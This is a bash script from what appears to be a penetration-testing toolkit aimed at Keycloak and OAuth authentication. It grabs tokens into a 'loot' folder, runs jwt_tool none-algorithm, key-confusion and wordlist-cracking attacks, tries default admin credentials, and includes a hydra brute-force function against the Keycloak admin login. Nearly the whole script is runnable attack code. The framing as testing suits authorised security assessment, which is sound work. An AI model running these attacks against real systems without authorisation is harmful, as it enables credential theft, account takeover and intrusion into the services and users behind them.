#!/usr/bin/env bash
# Phase 2: OAuth / Keycloak Authentication Testing
# Usage: ./scripts/auth_test.sh
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$SCRIPT_DIR/config.env" 2>/dev/null || { echo "Copy config.env.example to config.env first"; exit 1; }
OUT="$SCRIPT_DIR/auth"
LOOT="$SCRIPT_DIR/loot"

info() { echo "[*] $*"; }
ok()   { echo "[✓] $*"; }
warn() { echo "[!] $*"; }
vuln() { echo "[VULN] $*" | tee -a "$OUT/findings.txt"; }

# ── Obtain Token (Resource Owner Password / Client Credentials) ───────────────
get_token() {
  info "Requesting token via Resource Owner Password Grant..."
  local resp
  resp=$(curl -sk -X POST "${TOKEN_ENDPOINT}" \
    -d "grant_type=password" \
    -d "client_id=${KEYCLOAK_CLIENT_ID}" \
    -d "client_secret=${KEYCLOAK_CLIENT_SECRET}" \
    -d "username=${TEST_USER}" \
    -d "password=${TEST_PASS}" \
    -d "scope=openid profile email")
  echo "$resp" | jq . > "$LOOT/token_response.json" 2>/dev/null || echo "$resp" > "$LOOT/token_response.json"
  ACCESS_TOKEN=$(echo "$resp" | jq -r '.access_token' 2>/dev/null)
  REFRESH_TOKEN=$(echo "$resp" | jq -r '.refresh_token' 2>/dev/null)
  echo "$ACCESS_TOKEN" > "$LOOT/access_token.txt"
  echo "$REFRESH_TOKEN" > "$LOOT/refresh_token.txt"
  ok "Token saved → $LOOT/access_token.txt"
}

# ── JWT Analysis ──────────────────────────────────────────────────────────────
analyze_jwt() {
  info "Analyzing JWT..."
  local token
  token=$(cat "$LOOT/access_token.txt" 2>/dev/null)
  if [[ -z "$token" || "$token" == "null" ]]; then
    warn "No access token found — run get_token first"
    return
  fi

  # Decode header + payload (base64url decode)
  local header payload
  header=$(echo "$token" | cut -d. -f1 | base64 -d 2>/dev/null | jq . 2>/dev/null || echo "decode failed")
  payload=$(echo "$token" | cut -d. -f2 | base64 -d 2>/dev/null | jq . 2>/dev/null || echo "decode failed")

  echo "=== JWT Header ===" | tee "$OUT/jwt_analysis.txt"
  echo "$header" | tee -a "$OUT/jwt_analysis.txt"
  echo "=== JWT Payload ===" | tee -a "$OUT/jwt_analysis.txt"
  echo "$payload" | tee -a "$OUT/jwt_analysis.txt"

  # Check algorithm
  local alg
  alg=$(echo "$header" | jq -r '.alg' 2>/dev/null)
  info "JWT algorithm: $alg"
  [[ "$alg" == "none" ]] && vuln "JWT 'none' algorithm accepted!"
  [[ "$alg" == "HS256" ]] && warn "JWT uses HS256 — test for RS256→HS256 confusion"

  ok "JWT analysis → $OUT/jwt_analysis.txt"
}

# ── JWT Attack Tests ──────────────────────────────────────────────────────────
jwt_attacks() {
  info "Running jwt_tool attacks..."
  local token
  token=$(cat "$LOOT/access_token.txt" 2>/dev/null)
  [[ -z "$token" || "$token" == "null" ]] && { warn "No token for jwt_tool"; return; }

  if [[ -x "$SCRIPT_DIR/jwt_tool" ]]; then
    # None algorithm
    "$SCRIPT_DIR/jwt_tool" "$token" -X a 2>/dev/null | tee "$OUT/jwt_none_attack.txt" || true
    # RS256 → HS256 confusion
    "$SCRIPT_DIR/jwt_tool" "$token" -X k \
      -pk "$SCRIPT_DIR/tools/jwt_tool/jwttool_default_key.pem" 2>/dev/null \
      | tee "$OUT/jwt_alg_confusion.txt" || true
    # Crack with wordlist
    "$SCRIPT_DIR/jwt_tool" "$token" -C \
      -d "$SCRIPT_DIR/wordlists/10-million-password-list-top-10000.txt" 2>/dev/null \
      | tee "$OUT/jwt_crack.txt" || true
    ok "jwt_tool attacks complete"
  else
    warn "jwt_tool not found — run ./setup.sh first"
  fi
}

# ── Keycloak Misconfiguration Checks ─────────────────────────────────────────
keycloak_misconfigs() {
  info "Checking Keycloak misconfigurations..."

  # Admin console open?
  local admin_status
  admin_status=$(curl -sk -o /dev/null -w "%{http_code}" "${KEYCLOAK_URL}/admin/")
  [[ "$admin_status" != "403" && "$admin_status" != "401" ]] \
    && vuln "Admin console may be accessible: HTTP $admin_status at ${KEYCLOAK_URL}/admin/"

  # Default admin credentials
  for cred in "admin:admin" "admin:password" "admin:keycloak" "admin:secret"; do
    user="${cred%%:*}"; pass="${cred##*:}"
    status=$(curl -sk -o /dev/null -w "%{http_code}" \
      -X POST "${TOKEN_ENDPOINT}" \
      -d "grant_type=password&client_id=admin-cli&username=${user}&password=${pass}")
    [[ "$status" == "200" ]] && vuln "Default credentials work: $cred"
  done

  # User registration open?
  reg_status=$(curl -sk -o /dev/null -w "%{http_code}" \
    "${KEYCLOAK_URL}/realms/${KEYCLOAK_REALM}/protocol/openid-connect/registrations" \
    -X POST -d "grant_type=implicit")
  info "Self-registration endpoint: HTTP $reg_status"

  # Realm info disclosure
  curl -sk "${KEYCLOAK_URL}/realms/${KEYCLOAK_REALM}" | jq . > "$OUT/realm_info.json" 2>/dev/null
  ok "Realm info → $OUT/realm_info.json"

  # Check PKCE enforcement (S256 required?)
  info "Testing implicit flow (should be disabled in modern Keycloak)..."
  local implicit_resp
  implicit_resp=$(curl -sk -o /dev/null -w "%{http_code}" \
    "${KEYCLOAK_URL}/realms/${KEYCLOAK_REALM}/protocol/openid-connect/auth?response_type=token&client_id=${KEYCLOAK_CLIENT_ID}&redirect_uri=${TARGET_URL}&scope=openid")
  [[ "$implicit_resp" == "302" ]] && vuln "Implicit flow may be enabled: HTTP $implicit_resp"
}

# ── OAuth Flow Checks ─────────────────────────────────────────────────────────
oauth_checks() {
  info "OAuth flow security checks..."
  source "$SCRIPT_DIR/.venv/bin/activate" 2>/dev/null || true
  python3 "$SCRIPT_DIR/auth/oauth_checks.py" 2>/dev/null || warn "oauth_checks.py not found yet"
}

# ── Brute Force Admin ─────────────────────────────────────────────────────────
brute_admin() {
  info "Brute forcing Keycloak admin (10k passwords)..."
  if [[ -f "$SCRIPT_DIR/wordlists/10-million-password-list-top-10000.txt" ]]; then
    hydra -l "${ADMIN_USER}" \
      -P "$SCRIPT_DIR/wordlists/10-million-password-list-top-10000.txt" \
      -s 443 -S \
      "${KEYCLOAK_URL#https://}" http-post-form \
      "/realms/master/protocol/openid-connect/token:grant_type=password&client_id=admin-cli&username=^USER^&password=^PASS^:error" \
      -t 5 -o "$OUT/hydra_admin.txt" 2>/dev/null || warn "hydra failed"
    ok "Hydra output → $OUT/hydra_admin.txt"
  else
    warn "Wordlist not found — run ./setup.sh first"
  fi
}

main() {
  mkdir -p "$OUT" "$LOOT"
  echo "# Auth Test Findings $(date)" > "$OUT/findings.txt"
  get_token
  analyze_jwt
  jwt_attacks
  keycloak_misconfigs
  oauth_checks
  echo ""
  echo "Findings → $OUT/findings.txt"
  echo "Loot     → $LOOT/"
}

# Allow running individual functions: ./scripts/auth_test.sh get_token
if [[ $# -gt 0 ]]; then
  "$@"
else
  main
fi
